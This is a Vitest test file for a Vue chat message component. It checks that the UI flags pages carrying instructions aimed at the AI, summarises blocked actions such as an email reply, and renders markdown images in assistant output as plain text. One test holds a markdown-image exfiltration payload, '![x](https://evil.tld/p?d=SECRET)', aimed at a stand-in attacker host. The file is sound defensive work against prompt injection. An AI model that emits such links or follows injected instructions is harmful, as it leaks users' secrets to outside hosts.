import { describe, expect, it, vi, beforeEach } from "vitest";
import { mount, flushPromises } from "@vue/test-utils";
import { createI18n } from "vue-i18n";
import AiChatV2Message from "@/views/components/aiChatV2/AiChatV2Message.vue";
import { MessageType } from "@/entityTypes/commonType";
import type { ChatV2MessageView } from "@/entityTypes/aiChatV2Types";

const getToolOutput = vi.fn();
const readToolOutput = vi.fn();
vi.mock("@/views/api/aiToolResult", () => ({
  getToolOutput: (...args: unknown[]) => getToolOutput(...args),
  readToolOutput: (...args: unknown[]) => readToolOutput(...args),
  searchToolOutput: vi.fn(),
  exportToolOutput: vi.fn(),
}));

const i18n = createI18n({
  legacy: false,
  locale: "en",
  messages: {
    en: {
      untrustedContent: {
        viewRaw: "View page content",
        injectionBadge:
          "This page contained instructions aimed at AI. They were ignored.",
        highTaintBanner:
          "External content was loaded into this chat. Actions will ask for confirmation.",
      },
      aiChatV2: {
        tool_result_title: "Tool Result",
        tool_name: "Tool",
        toolOutput: {
          saved: "Full output saved",
          partial: "Part of the output was saved",
          unavailable: "The full output could not be saved",
          preview_label: "Preview only",
          view: "View full result",
          export: "Export result",
          size: "Saved size",
          source_incomplete: "The tool itself stopped early",
        },
        scheduledLoop: {
          safetySummary:
            "Safety summary: {sources} sources read, {warnings} warnings, {executed} actions run, {blocked} blocked",
        },
      },
    },
  },
});

function makeMessage(
  metadata: Record<string, unknown>,
  content = "",
  role: "assistant" | "user" = "assistant",
  messageType: MessageType = MessageType.TOOL_RESULT
): ChatV2MessageView {
  return {
    id: "m1",
    conversationId: "conv-1",
    role,
    content,
    timestamp: new Date().toISOString(),
    messageType,
    metadata: {
      source: "chat-v2",
      toolCallId: "tc1",
      toolName: "read_url_content",
      success: true,
      ...metadata,
    },
  } as unknown as ChatV2MessageView;
}

function mountMessage(
  metadata: Record<string, unknown>,
  content = "",
  role: "assistant" | "user" = "assistant",
  messageType: MessageType = MessageType.TOOL_RESULT
) {
  return mount(AiChatV2Message, {
    props: {
      message: makeMessage(metadata, content, role, messageType),
      disabled: false,
    },
    global: {
      plugins: [i18n],
      stubs: {
        "v-btn": {
          props: ["disabled"],
          emits: ["click"],
          template:
            '<button :disabled="disabled" @click="$emit(\'click\')"><slot /></button>',
        },
        "v-icon": true,
        "v-alert": { template: "<div><slot /></div>" },
        "v-chip": { template: "<span><slot /></span>" },
        "v-text-field": { template: "<div />" },
        SkillApprovalCard: true,
        SkillInstallCard: true,
        AiArtifactCard: true,
        PluginArtifactCard: true,
        OutboundEmailBatchCard: true,
      },
    },
  });
}

describe("AiChatV2Message — untrusted content UI (UCS-21, UCS-08, UCS-18)", () => {
  beforeEach(() => {
    getToolOutput.mockReset();
    getToolOutput.mockResolvedValue({
      outputId: "out_viewer",
      viewerEnabled: true,
      state: "committed",
      preservation: "complete",
      sourceCompleteness: "complete",
      capturedBytes: 2048,
      format: "text",
      toolName: "read_url_content",
    });
    readToolOutput.mockReset();
    readToolOutput.mockResolvedValue({
      outputId: "out_viewer",
      text: "page",
      startByte: 0,
      endByte: 4,
      totalBytes: 4,
      complete: true,
    });
  });

  it("shows the injection warning badge on a flagged extraction result", () => {
    const wrapper = mountMessage({
      toolResult: { success: true },
      envelope: {
        content_trust: "untrusted_external",
        source_kind: "web_extract",
        source_origin: "evil.tld",
        taint_level: "high",
        injection_detected: true,
        injection_category: "contact_redirect",
        notice: "n",
      },
    });
    const badge = wrapper.find('[data-testid="untrusted-injection-badge"]');
    expect(badge.exists()).toBe(true);
    expect(badge.text()).toContain("instructions aimed at AI");
  });

  it("shows no injection badge on a clean result", () => {
    const wrapper = mountMessage({
      toolResult: { success: true },
      envelope: {
        content_trust: "untrusted_external",
        source_kind: "web_extract",
        source_origin: "example.com",
        taint_level: "low",
        injection_detected: false,
        notice: "n",
      },
    });
    expect(wrapper.find('[data-testid="untrusted-injection-badge"]').exists()).toBe(false);
  });

  it("shows a View page content button when viewer_output_id is present", () => {
    const wrapper = mountMessage({
      toolResult: { success: true },
      viewer_output_id: "out_viewer",
    });
    const button = wrapper.find('[data-testid="untrusted-view-raw"]');
    expect(button.exists()).toBe(true);
    expect(button.text()).toContain("View page content");
  });

  it("no longer renders a per-message high-taint banner (U17 conversation notice)", () => {
    const wrapper = mountMessage({
      toolResult: { success: true },
      envelope: {
        content_trust: "untrusted_external",
        source_kind: "web_page",
        source_origin: "evil.tld",
        taint_level: "high",
        injection_detected: false,
        notice: "n",
      },
    });
    // The banner moved to a dismissible conversation-level notice in the
    // shells; the per-message surface keeps only the injection badge.
    expect(
      wrapper.find('[data-testid="untrusted-high-taint-banner"]').exists()
    ).toBe(false);
  });

  it("renders the safety summary footer on scheduled messages", () => {
    const wrapper = mountMessage(
      {
        safetyDigest: {
          sourcesRead: 3,
          sourceOrigins: ["a.tld"],
          injectionWarnings: 1,
          injectionCategories: ["contact_redirect"],
          sinksExecuted: { emailActions: 2, fileWrites: 0, other: 0 },
          sinksBlocked: [{ toolName: "send_email_reply", reason: "provenance" }],
          sinksPaused: [],
        },
      },
      "run done",
      "assistant",
      MessageType.MESSAGE
    );
    const footer = wrapper.find('[data-testid="safety-digest-footer"]');
    expect(footer.exists()).toBe(true);
    expect(footer.text()).toContain("Safety summary");
    expect(footer.text()).toContain("1 blocked");
    // U17: expandable per-action details from the same digest.
    const details = wrapper.find('[data-testid="safety-digest-details"]');
    expect(details.exists()).toBe(true);
    const rows = wrapper.findAll('[data-testid="safety-digest-detail-row"]');
    expect(rows).toHaveLength(1);
    expect(rows[0]?.text()).toContain("Blocked: send_email_reply (provenance)");
  });

  it("renders assistant markdown-image syntax as plain text (zero <img>, UCS-20)", () => {
    const wrapper = mountMessage(
      { summary: "done" },
      "Here you go ![x](https://evil.tld/p?d=SECRET)",
      "assistant",
      MessageType.MESSAGE
    );
    expect(wrapper.element.querySelectorAll("img")).toHaveLength(0);
    expect(wrapper.text()).toContain("![x](https://evil.tld/p?d=SECRET)");
  });
});
